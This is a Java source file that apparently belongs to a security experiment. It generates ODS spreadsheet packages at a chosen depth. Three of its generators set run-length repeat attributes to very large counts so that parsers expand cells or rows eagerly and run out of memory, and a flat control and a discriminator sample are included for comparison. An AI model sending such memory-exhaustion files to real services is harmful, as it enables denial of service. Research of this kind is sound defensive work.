package io.github.ssc_fort.experiments.sods;

/** Depth-parameterised SODS ODF-package generators g(n). Pure construction; no library needed. */
public final class SodsGenerators {

    private SodsGenerators() {}

    // 01-columns-repeated: table:number-columns-repeated=N -> eager cell expansion (OOM)
    public static byte[] columnsRepeated(int depth) {
        long N = (long) Math.max(1, depth) * 100000L;
        String rows = "<table:table-row><table:table-cell table:number-columns-repeated=\"" + N + "\"><text:p>1</text:p></table:table-cell></table:table-row>";
        return odf("application/vnd.oasis.opendocument.spreadsheet", contentOds(rows));
    }

    // 02-rows-repeated: table:number-rows-repeated=N -> eager row expansion (OOM)
    public static byte[] rowsRepeated(int depth) {
        long N = (long) Math.max(1, depth) * 100000L;
        String rows = "<table:table-row table:number-rows-repeated=\"" + N + "\"><table:table-cell><text:p>1</text:p></table:table-cell></table:table-row>";
        return odf("application/vnd.oasis.opendocument.spreadsheet", contentOds(rows));
    }

    // 03-repeated-area: rows-repeated x columns-repeated -> N*N cells (OOM)
    public static byte[] repeatedArea(int depth) {
        long N = (long) Math.max(1, depth) * 100L;
        String rows = "<table:table-row table:number-rows-repeated=\"" + N + "\"><table:table-cell table:number-columns-repeated=\"" + N + "\"><text:p>1</text:p></table:table-cell></table:table-row>";
        return odf("application/vnd.oasis.opendocument.spreadsheet", contentOds(rows));
    }

    // 04-flat-rows: n real rows (no run-length) -> width, not a bomb (discriminator)
    public static byte[] flatRows(int depth) {
        int n = Math.max(1, depth) * 1000;
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < n; i++) sb.append("<table:table-row><table:table-cell><text:p>1</text:p></table:table-cell></table:table-row>");
        return odf("application/vnd.oasis.opendocument.spreadsheet", contentOds(sb.toString()));
    }

    // control: linear baseline
    public static byte[] flat(int depth) {
        return odf("application/vnd.oasis.opendocument.spreadsheet", contentOds("<table:table-row><table:table-cell><text:p>1</text:p></table:table-cell></table:table-row>"));
    }

    public static void main(String[] args) throws Exception {
        String dir = args.length > 0 ? args[0] : ".";
        int n = args.length > 1 ? Integer.parseInt(args[1]) : 6;
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "columns-repeated-" + n + ".ods"), columnsRepeated(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "rows-repeated-" + n + ".ods"), rowsRepeated(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "repeated-area-" + n + ".ods"), repeatedArea(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "flat-rows-" + n + ".ods"), flatRows(n));
        System.out.println("wrote 4 samples at depth " + n);
    }

    static byte[] odf(String mimetype, String content) {
        try {
            java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
            java.util.zip.ZipOutputStream z = new java.util.zip.ZipOutputStream(bos);
            byte[] mt = mimetype.getBytes(java.nio.charset.StandardCharsets.UTF_8);
            java.util.zip.ZipEntry e = new java.util.zip.ZipEntry("mimetype");
            e.setMethod(java.util.zip.ZipEntry.STORED); e.setSize(mt.length);
            java.util.zip.CRC32 crc = new java.util.zip.CRC32(); crc.update(mt); e.setCrc(crc.getValue());
            z.putNextEntry(e); z.write(mt); z.closeEntry();
            z.putNextEntry(new java.util.zip.ZipEntry("content.xml"));
            z.write(content.getBytes(java.nio.charset.StandardCharsets.UTF_8)); z.closeEntry();
            z.putNextEntry(new java.util.zip.ZipEntry("META-INF/manifest.xml"));
            z.write(manifest(mimetype).getBytes(java.nio.charset.StandardCharsets.UTF_8)); z.closeEntry();
            z.close();
            return bos.toByteArray();
        } catch (java.io.IOException ex) { throw new RuntimeException(ex); }
    }
    static String manifest(String mt) {
        return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
            + "<manifest:manifest xmlns:manifest=\"urn:oasis:names:tc:opendocument:xmlns:manifest:1.0\" manifest:version=\"1.2\">"
            + "<manifest:file-entry manifest:full-path=\"/\" manifest:media-type=\"" + mt + "\"/>"
            + "<manifest:file-entry manifest:full-path=\"content.xml\" manifest:media-type=\"text/xml\"/>"
            + "</manifest:manifest>";
    }
    static String contentOdt(String body) {
        return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
            + "<office:document-content xmlns:office=\"urn:oasis:names:tc:opendocument:xmlns:office:1.0\""
            + " xmlns:text=\"urn:oasis:names:tc:opendocument:xmlns:text:1.0\""
            + " xmlns:draw=\"urn:oasis:names:tc:opendocument:xmlns:drawing:1.0\" office:version=\"1.2\">"
            + "<office:body><office:text>" + body + "</office:text></office:body></office:document-content>";
    }
    static String contentOds(String rows) {
        return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
            + "<office:document-content xmlns:office=\"urn:oasis:names:tc:opendocument:xmlns:office:1.0\""
            + " xmlns:table=\"urn:oasis:names:tc:opendocument:xmlns:table:1.0\""
            + " xmlns:text=\"urn:oasis:names:tc:opendocument:xmlns:text:1.0\" office:version=\"1.2\">"
            + "<office:body><office:spreadsheet><table:table table:name=\"Sheet1\">"
            + rows + "</table:table></office:spreadsheet></office:body></office:document-content>";
    }
}
